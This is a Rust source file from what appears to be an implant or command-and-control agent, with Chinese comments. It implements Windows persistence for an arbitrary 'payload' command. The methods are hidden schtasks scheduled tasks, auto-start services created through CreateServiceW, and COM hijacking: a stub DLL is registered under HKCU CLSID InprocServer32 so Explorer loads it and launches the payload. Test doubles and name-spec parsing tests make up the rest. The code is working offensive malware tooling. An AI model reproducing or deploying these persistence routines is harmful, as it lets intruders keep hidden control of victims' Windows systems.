    // 这样空库上重复卸载会像真实 schtasks 一样报 not found，而不是假装删掉了。
    if matches!(op, PhantomPersistOp::Remove) && !stub_path.exists() {
        return Ok(format!(
            "scheduled task persistence not found ({} trigger): {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    if matches!(op, PhantomPersistOp::Remove) {
        // 删掉 stub 等于任务已被移除，后续再删就会走到上面的 not found 分支。
        std::fs::remove_file(stub_path)
            .map_err(|e| format!("remove {}: {e}", stub_path.display()))?;
    } else {
        let args = scheduled_task_arguments(op, command, scope);
        write_text_file(stub_path, &args.join("\n"))?;
    }

    let verb = match op {
        PhantomPersistOp::Install => "installed",
        PhantomPersistOp::Remove => "removed",
    };
    Ok(format!(
        "scheduled task persistence {verb} ({} trigger) at {}",
        describe_scheduled_task(scope),
        stub_path.display()
    ))
}

#[cfg(windows)]
fn persist_scheduled_task_impl(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return scheduled_task_stub(&paths.scheduled_task_stub, op, command, scope);
    }

    use std::os::windows::process::CommandExt;
    use std::process::Command;

    let args = scheduled_task_arguments(op, command, scope);
    let output = Command::new("schtasks")
        .args(&args)
        .creation_flags(CREATE_NO_WINDOW)
        .output()
        .map_err(|e| format!("spawn schtasks: {e}"))?;

    let stdout = String::from_utf8_lossy(&output.stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
    let combined = format!("{stdout}\n{stderr}").trim().to_string();

    if output.status.success() {
        let verb = match op {
            PhantomPersistOp::Install => "installed",
            PhantomPersistOp::Remove => "removed",
        };
        return Ok(format!(
            "scheduled task persistence {verb} ({} trigger) as {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    // 删除一个本来就不存在的任务时 schtasks 也返回非 0，这是幂等卸载，不算失败。
    if matches!(op, PhantomPersistOp::Remove) && scheduled_task_missing(&combined) {
        return Ok(format!(
            "scheduled task persistence not found ({} trigger): {}",
            describe_scheduled_task(scope),
            scheduled_task_name(scope)
        ));
    }

    // 其余情况一律原样带出，包括「拒绝访问」——说明当前令牌不够，不能假装成功。
    Err(format!("schtasks exit {:?}: {combined}", output.status.code()))
}

#[cfg(not(windows))]
fn persist_scheduled_task_impl(
    op: PhantomPersistOp,
    command: &str,
    scope: ScheduledTaskScope,
) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return scheduled_task_stub(&paths.scheduled_task_stub, op, command, scope);
    }
    let _ = (op, command, scope);
    Err("CommandPersist is only available on Windows builds".to_string())
}

// ─── Windows 服务持久化 ──────────────────────────────────────────────────

pub(super) fn persist_service(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    match persist_service_impl(op, command) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("service persistence failed: {message}")),
    }
}

/// 测试替身：记录本次要装/要删的服务，不碰真实 SCM。
#[cfg(any(test, not(windows)))]
fn persist_service_stub(
    stub_path: &Path,
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    let current_names = names();
    let service_name = current_names.service_name.as_str();
    // 替身里「服务已注册」就等于 stub 文件存在。删除前先判存在性，
    // 空库上重复卸载要像真实 OpenServiceW 一样报 not found，不能假装成功。
    if matches!(op, PhantomPersistOp::Remove) {
        if !stub_path.exists() {
            return Ok(format!("service persistence not found: {service_name}"));
        }
        std::fs::remove_file(stub_path)
            .map_err(|e| format!("remove {}: {e}", stub_path.display()))?;
        return Ok(format!(
            "service persistence removed: {service_name} ({})",
            stub_path.display()
        ));
    }

    // 这里必须真插值：早先写成 `{{service_name}}`，落盘的是字面量，
    // 从 stub 根本看不出实际服务名，测试也抓不到。
    let record = format!("install\n{service_name}\n{command}");
    write_text_file(stub_path, &record)?;
    Ok(format!("service persistence installed as {service_name} ({})", stub_path.display()))
}

#[cfg(windows)]
#[allow(unsafe_code)]
fn persist_service_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    let current_names = names();
    let service_name = current_names.service_name.as_str();
    let service_display = current_names.service_display.as_str();
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_service_stub(&paths.service_stub, op, command);
    }

    use core::ptr;
    use windows_sys::Win32::Foundation::{
        ERROR_SERVICE_DOES_NOT_EXIST, ERROR_SERVICE_EXISTS, GetLastError,
    };
    use windows_sys::Win32::System::Services::{
        ChangeServiceConfigW, CloseServiceHandle, CreateServiceW, DeleteService, OpenSCManagerW,
        OpenServiceW, SC_MANAGER_CREATE_SERVICE, SERVICE_ALL_ACCESS, SERVICE_AUTO_START,
        SERVICE_CHANGE_CONFIG, SERVICE_ERROR_IGNORE, SERVICE_NO_CHANGE, SERVICE_WIN32_OWN_PROCESS,
    };

    let service_name_wide: Vec<u16> = format!("{service_name}\0").encode_utf16().collect();
    let display_name_wide: Vec<u16> = format!("{service_display}\0").encode_utf16().collect();
    let binary_path: Vec<u16> = format!("{command}\0").encode_utf16().collect();

    // SAFETY: OpenSCManagerW 只读入常量指针并返回句柄；失败返回 null，下方已判空。
    let scm = unsafe { OpenSCManagerW(ptr::null(), ptr::null(), SC_MANAGER_CREATE_SERVICE) };
    if scm.is_null() {
        // SAFETY: GetLastError 无参数、无副作用。
        let error = unsafe { GetLastError() };
        return Err(format!("OpenSCManagerW failed with {error} (需要管理员令牌)"));
    }

    let result = (|| -> Result<String, String> {
        match op {
            PhantomPersistOp::Install => {
                // SAFETY: 所有 PCWSTR 参数都指向本函数栈上、以 NUL 结尾的 UTF-16 缓冲。
                let handle = unsafe {
                    CreateServiceW(
                        scm,
                        service_name_wide.as_ptr(),
                        display_name_wide.as_ptr(),
                        SERVICE_ALL_ACCESS,
                        SERVICE_WIN32_OWN_PROCESS,
                        SERVICE_AUTO_START,
                        SERVICE_ERROR_IGNORE,
                        binary_path.as_ptr(),
                        ptr::null(),
                        ptr::null_mut(),
                        ptr::null(),
                        ptr::null(),
                        ptr::null(),
                    )
                };
                if !handle.is_null() {
                    // SAFETY: handle 由 CreateServiceW 返回，关闭后不再使用。
                    unsafe { CloseServiceHandle(handle) };
                    return Ok(format!("service persistence installed as {service_name}"));
                }
                // SAFETY: GetLastError 无参数、无副作用。
                let error = unsafe { GetLastError() };
                if error != ERROR_SERVICE_EXISTS {
                    return Err(format!("CreateServiceW failed with {error}"));
                }
                // 服务已经存在：改写二进制路径，避免重复安装后仍跑旧载荷。
                // SAFETY: 同上，句柄判空后才使用。
                let existing =
                    unsafe { OpenServiceW(scm, service_name_wide.as_ptr(), SERVICE_CHANGE_CONFIG) };
                if existing.is_null() {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("OpenServiceW(change) failed with {error}"));
                }
                // SAFETY: existing 是有效句柄；SERVICE_NO_CHANGE 表示该字段保持原值。
                let changed = unsafe {
                    ChangeServiceConfigW(
                        existing,
                        SERVICE_NO_CHANGE,
                        SERVICE_NO_CHANGE,
                        SERVICE_NO_CHANGE,
                        binary_path.as_ptr(),
                        ptr::null(),
                        ptr::null_mut(),
                        ptr::null(),
                        ptr::null(),
                        ptr::null(),
                        display_name_wide.as_ptr(),
                    )
                };
                // SAFETY: 句柄用完即关，之后不再解引用。
                unsafe { CloseServiceHandle(existing) };
                if changed == 0 {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("ChangeServiceConfigW failed with {error}"));
                }
                Ok(format!("service persistence updated as {service_name}"))
            }
            PhantomPersistOp::Remove => {
                // SAFETY: 句柄判空后才使用。
                let handle =
                    unsafe { OpenServiceW(scm, service_name_wide.as_ptr(), SERVICE_DELETE_ACCESS) };
                if handle.is_null() {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    if error == ERROR_SERVICE_DOES_NOT_EXIST {
                        return Ok(format!("service persistence not found: {service_name}"));
                    }
                    return Err(format!("OpenServiceW(delete) failed with {error}"));
                }
                // SAFETY: handle 有效；DeleteService 只标记删除，关闭句柄即生效。
                let deleted = unsafe { DeleteService(handle) };
                // SAFETY: 句柄用完即关。
                unsafe { CloseServiceHandle(handle) };
                if deleted == 0 {
                    // SAFETY: GetLastError 无参数、无副作用。
                    let error = unsafe { GetLastError() };
                    return Err(format!("DeleteService failed with {error}"));
                }
                Ok(format!("service persistence removed: {service_name}"))
            }
        }
    })();

    // SAFETY: scm 由 OpenSCManagerW 返回且非空，关闭后函数即返回。
    unsafe { CloseServiceHandle(scm) };
    result
}

#[cfg(not(windows))]
fn persist_service_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_service_stub(&paths.service_stub, op, command);
    }
    let _ = (op, command);
    Err("CommandPersist is only available on Windows builds".to_string())
}

// ─── COM 劫持持久化 ──────────────────────────────────────────────────────

pub(super) fn persist_com_hijack(
    op: PhantomPersistOp,
    command: &str,
    stub_dll: &[u8],
) -> Result<String, String> {
    if matches!(op, PhantomPersistOp::Install) && (stub_dll.len() < 2 || &stub_dll[..2] != b"MZ") {
        return Err("COM hijack persistence failed: stub DLL missing or not a PE".to_owned());
    }
    match persist_com_hijack_impl(op, command, stub_dll) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("COM hijack persistence failed: {message}")),
    }
}

/// `winstub.cfg` 内容：一行注释 + 一行完整载荷命令行。
/// 要求绝对路径：Explorer 的工作目录不可控，相对路径会找不到文件。
fn com_stub_ini_contents(command: &str) -> Result<String, String> {
    // 命令行可以带参数，但可执行文件本体必须是绝对路径。
    let program = command.split_whitespace().next().unwrap_or("");
    if !Path::new(program).is_absolute() {
        return Err(format!("COM hijack stub requires an absolute payload path, got `{command}`"));
    }
    Ok(format!("# first non-comment line is the command line\n{command}\n"))
}

/// 测试替身：把 stub DLL / ini / 记录文件写进临时目录，绝不碰真实注册表。
#[cfg(any(test, not(windows)))]
fn persist_com_hijack_stub(
    stub_record_path: &Path,
    dll_path: &Path,
    ini_path: &Path,
    scriptlet_path: &Path,
    op: PhantomPersistOp,
    command: &str,
    stub_dll: &[u8],
) -> Result<String, String> {
    let current_names = names();
    let com_clsid = current_names.com_clsid.as_str();
    match op {
        PhantomPersistOp::Install => {
            let ini_contents = com_stub_ini_contents(command)?;
            if let Some(parent) = dll_path.parent() {
                std::fs::create_dir_all(parent)
                    .map_err(|e| format!("create {}: {e}", parent.display()))?;
            }
            std::fs::write(dll_path, stub_dll)
                .map_err(|e| format!("write {}: {e}", dll_path.display()))?;
            write_text_file(ini_path, &ini_contents)?;
            let record = format!(
                "CLSID={com_clsid}\n\
InprocServer32={}\n\
ThreadingModel=Both",
                dll_path.display()
            );
            write_text_file(stub_record_path, &record)?;
            Ok(format!("COM hijack persistence installed (stub) -> {}", dll_path.display()))
        }
        PhantomPersistOp::Remove => {
            let mut removed_any = false;
            for path in [dll_path, ini_path, scriptlet_path] {
                if path.exists() {
                    std::fs::remove_file(path)
                        .map_err(|e| format!("remove {}: {e}", path.display()))?;
                    removed_any = true;
                }
            }
            if stub_record_path.exists() {
                std::fs::remove_file(stub_record_path)
                    .map_err(|e| format!("remove {}: {e}", stub_record_path.display()))?;
                removed_any = true;
            }
            if removed_any {
                Ok(format!("COM hijack persistence removed from {}", stub_record_path.display()))
            } else {
                Ok(format!("COM hijack persistence not found at {}", stub_record_path.display()))
            }
        }
    }
}

/// 写一个 `REG_SZ` 值；`value_name` 为 `None` 时写键的默认值。
#[cfg(windows)]
#[allow(unsafe_code)]
fn write_registry_string(
    root: windows_sys::Win32::System::Registry::HKEY,
    subkey: &str,
    value_name: Option<&str>,
    value: &str,
) -> Result<(), String> {
    use windows_sys::Win32::System::Registry::{
        HKEY, KEY_WRITE, REG_OPTION_NON_VOLATILE, REG_SZ, RegCloseKey, RegCreateKeyExW,
        RegSetValueExW,
    };

    let subkey_w: Vec<u16> = format!("{subkey}\0").encode_utf16().collect();
    let mut key: HKEY = core::ptr::null_mut();
    // SAFETY: subkey_w 是 NUL 结尾的 UTF-16；key 为输出句柄，失败时保持 null。
    let status = unsafe {
        RegCreateKeyExW(
            root,
            subkey_w.as_ptr(),
            0,
            core::ptr::null_mut(),
            REG_OPTION_NON_VOLATILE,
            KEY_WRITE,
            core::ptr::null(),
            &mut key,
            core::ptr::null_mut(),
        )
    };
    if status != 0 {
        return Err(format!("RegCreateKeyExW({subkey}) failed with {status}"));
    }

    // 默认值用空字符串表示（lpValueName 指向 "\0"），命名值用各自名字。
    let value_name_w: Vec<u16> = match value_name {
        Some(name) => format!("{name}\0").encode_utf16().collect(),
        None => vec![0u16],
    };
    let data: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
    let byte_len = data
        .len()
        .checked_mul(2)
        .and_then(|bytes| u32::try_from(bytes).ok())
        .ok_or_else(|| "registry value too large".to_string())?;
    // SAFETY: key 有效；data 指向以 NUL 结尾的 UTF-16 缓冲，长度按字节给出。
    let status = unsafe {
        RegSetValueExW(key, value_name_w.as_ptr(), 0, REG_SZ, data.as_ptr().cast(), byte_len)
    };
    // SAFETY: key 用完即关。
    unsafe { RegCloseKey(key) };
    if status == 0 { Ok(()) } else { Err(format!("RegSetValueExW({subkey}) failed with {status}")) }
}

/// 递归删除注册表子树；返回 `false` 表示本来就不存在（幂等卸载）。
#[cfg(windows)]
#[allow(unsafe_code)]
fn remove_registry_tree(
    root: windows_sys::Win32::System::Registry::HKEY,
    subkey: &str,
) -> Result<bool, String> {
    use windows_sys::Win32::Foundation::ERROR_FILE_NOT_FOUND;
    use windows_sys::Win32::System::Registry::RegDeleteTreeW;

    let subkey_w: Vec<u16> = format!("{subkey}\0").encode_utf16().collect();
    // SAFETY: subkey_w 是 NUL 结尾的 UTF-16，root 是调用方传入的合法 HKEY。
    let status = unsafe { RegDeleteTreeW(root, subkey_w.as_ptr()) };
    if status == 0 {
        Ok(true)
    } else if status == ERROR_FILE_NOT_FOUND {
        Ok(false)
    } else {
        Err(format!("RegDeleteTreeW({subkey}) failed with {status}"))
    }
}

#[cfg(windows)]
fn persist_com_hijack_impl(
    op: PhantomPersistOp,
    command: &str,
    stub_dll: &[u8],
) -> Result<String, String> {
    let current_names = names();
    let com_clsid = current_names.com_clsid.as_str();
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_com_hijack_stub(
            &paths.com_hijack_stub,
            &paths.com_stub_dll,
            &paths.com_stub_ini,
            &paths.com_scriptlet,
            op,
            command,
            stub_dll,
        );
    }

    use windows_sys::Win32::System::Registry::HKEY_CURRENT_USER;

    let paths = persist_paths()?;
    let clsid_key = format!("Software\\Classes\\CLSID\\{com_clsid}");

    match op {
        PhantomPersistOp::Install => {
            // 先清旧键：兼容历史写 `ScriptletURL` 的 .sct 形态，保证重复安装幂等。
            let _ = remove_registry_tree(HKEY_CURRENT_USER, &clsid_key)?;
            let ini_contents = com_stub_ini_contents(command)?;
            if let Some(parent) = paths.com_stub_dll.parent() {
                std::fs::create_dir_all(parent)
                    .map_err(|e| format!("create {}: {e}", parent.display()))?;
            }
            std::fs::write(&paths.com_stub_dll, stub_dll)
                .map_err(|e| format!("write {}: {e}", paths.com_stub_dll.display()))?;
            write_text_file(&paths.com_stub_ini, &ini_contents)?;

            // InprocServer32 只能指向 DLL；stub 自己再按 ini 拉起载荷。
            // ThreadingModel=Both 让 Explorer 在任意套间都能实例化这个类。
            let inproc_key = format!("{clsid_key}\\InprocServer32");
            write_registry_string(
                HKEY_CURRENT_USER,
                &inproc_key,
                None,
                &paths.com_stub_dll.to_string_lossy(),
            )?;
            write_registry_string(HKEY_CURRENT_USER, &inproc_key, Some("ThreadingModel"), "Both")?;

            Ok(format!(
                "COM hijack persistence installed at HKCU\\{clsid_key} -> {}",
                paths.com_stub_dll.display()
            ))
        }
        PhantomPersistOp::Remove => {
            let removed = remove_registry_tree(HKEY_CURRENT_USER, &clsid_key)?;
            let mut removed_files = false;
            for path in [&paths.com_stub_dll, &paths.com_stub_ini, &paths.com_scriptlet] {
                if path.exists() {
                    std::fs::remove_file(path)
                        .map_err(|e| format!("remove {}: {e}", path.display()))?;
                    removed_files = true;
                }
            }
            if removed || removed_files {
                Ok(format!("COM hijack persistence removed from HKCU\\{clsid_key}"))
            } else {
                Ok(format!("COM hijack persistence not found at HKCU\\{clsid_key}"))
            }
        }
    }
}

#[cfg(not(windows))]
fn persist_com_hijack_impl(
    op: PhantomPersistOp,
    command: &str,
    stub_dll: &[u8],
) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_com_hijack_stub(
            &paths.com_hijack_stub,
            &paths.com_stub_dll,
            &paths.com_stub_ini,
            &paths.com_scriptlet,
            op,
            command,
            stub_dll,
        );
    }
    let _ = (op, command, stub_dll);
    Err("CommandPersist is only available on Windows builds".to_string())
}

#[cfg(test)]
#[derive(Clone, Debug)]
pub(super) struct TestPersistPaths {
    paths: PersistPaths,
}

#[cfg(test)]
static TEST_PERSIST_PATHS: std::sync::OnceLock<std::sync::Mutex<Option<TestPersistPaths>>> =
    std::sync::OnceLock::new();

#[cfg(test)]
static TEST_PERSIST_LOCK: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();

#[cfg(test)]
fn test_persist_paths_override() -> Option<PersistPaths> {
    TEST_PERSIST_PATHS
        .get_or_init(|| std::sync::Mutex::new(None))
        .lock()
        .expect("test persist paths mutex poisoned")
        .as_ref()
        .map(|value| value.paths.clone())
}

#[cfg(test)]
pub(super) struct TestPersistGuard {
    _lock: std::sync::MutexGuard<'static, ()>,
}

#[cfg(test)]
impl TestPersistGuard {
    pub(super) fn install(base: &Path) -> Self {
        let current_names = names();
        let run_value = current_names.run_value.as_str();
        let startup_file = current_names.startup_file.as_str();
        let sct_name = current_names.sct_name.as_str();
        let stub_dll_name = current_names.stub_dll_name.as_str();
        let stub_ini_name = current_names.stub_ini_name.as_str();
        let lock = TEST_PERSIST_LOCK
            .get_or_init(|| std::sync::Mutex::new(()))
            .lock()
            .expect("test persist lock poisoned");
        let paths = PersistPaths {
            registry_run_value: base.join("registry").join(run_value),
            startup_script: base.join("startup").join(startup_file),
            powershell_profile: base.join("powershell").join("Microsoft.PowerShell_profile.ps1"),
            com_scriptlet: base.join("com").join(sct_name),
            com_stub_dll: base.join("com").join(stub_dll_name),
            com_stub_ini: base.join("com").join(stub_ini_name),
            scheduled_task_stub: base.join("schtasks.stub"),
            service_stub: base.join("service.stub"),
            com_hijack_stub: base.join("com_hijack.stub"),
        };
        *TEST_PERSIST_PATHS
            .get_or_init(|| std::sync::Mutex::new(None))
            .lock()
            .expect("test persist paths mutex poisoned") = Some(TestPersistPaths { paths });
        Self { _lock: lock }
    }
}

#[cfg(test)]
impl Drop for TestPersistGuard {
    fn drop(&mut self) {
        *TEST_PERSIST_PATHS
            .get_or_init(|| std::sync::Mutex::new(None))
            .lock()
            .expect("test persist paths mutex poisoned") = None;
    }
}

#[cfg(test)]
mod name_spec_tests {
    use super::*;

    /// 构造测试用 TLV spec。
    fn spec(fields: &[(u8, &str)]) -> Vec<u8> {
        let mut blob = PERSIST_SPEC_MAGIC.to_vec();
        blob.push(PERSIST_SPEC_VERSION);
        for (tag, value) in fields {
            let len = u16::try_from(value.len()).expect("test value fits u16");
            blob.push(*tag);
            blob.extend_from_slice(&len.to_le_bytes());
            blob.extend_from_slice(value.as_bytes());
        }
        blob
    }

    #[test]
    fn parse_applies_every_tlv_tag() {
        let blob = spec(&[
            (PERSIST_TAG_RUN_VALUE, "run"),
            (PERSIST_TAG_STARTUP_FILE, "startup.cmd"),
            (PERSIST_TAG_PS_MARKER, "# marker"),
            (PERSIST_TAG_TASK_USER, "task-user"),
            (PERSIST_TAG_TASK_SYSTEM, "task-system"),
            (PERSIST_TAG_SERVICE_NAME, "service"),
            (PERSIST_TAG_SERVICE_DISPLAY, "Display Service"),
            (PERSIST_TAG_DATA_DIR, "data"),
            (PERSIST_TAG_SCT_NAME, "legacy.sct"),
            (PERSIST_TAG_STUB_DLL_NAME, "stub.dll"),
            (PERSIST_TAG_STUB_INI_NAME, "stub.ini"),
            (PERSIST_TAG_COM_CLSID, "{test-clsid}"),
        ]);
        let parsed = parse_persist_names(&blob).expect("valid spec");
        assert_eq!(parsed.run_value, "run");
        assert_eq!(parsed.startup_file, "startup.cmd");
        assert_eq!(parsed.ps_marker, "# marker");
        assert_eq!(parsed.task_user, "task-user");
        assert_eq!(parsed.task_system, "task-system");
        assert_eq!(parsed.service_name, "service");
        assert_eq!(parsed.service_display, "Display Service");
        assert_eq!(parsed.data_dir, "data");
        assert_eq!(parsed.sct_name, "legacy.sct");
        assert_eq!(parsed.stub_dll_name, "stub.dll");
        assert_eq!(parsed.stub_ini_name, "stub.ini");
        assert_eq!(parsed.com_clsid, "{test-clsid}");
    }

    #[test]
    fn unknown_version_is_rejected_instead_of_falling_back() {
        let mut blob = spec(&[(PERSIST_TAG_RUN_VALUE, "run")]);
        blob[4] = PERSIST_SPEC_VERSION.wrapping_add(1);
        assert!(parse_persist_names(&blob).is_none());
    }

    #[test]
    fn incomplete_spec_is_rejected() {
        assert!(parse_persist_names(&spec(&[])).is_none());
        assert!(
            parse_persist_names(&spec(&[(PERSIST_TAG_RUN_VALUE, "run")])).is_none(),
            "缺少其余字段时不能静默回退到默认名称"
        );
    }
}
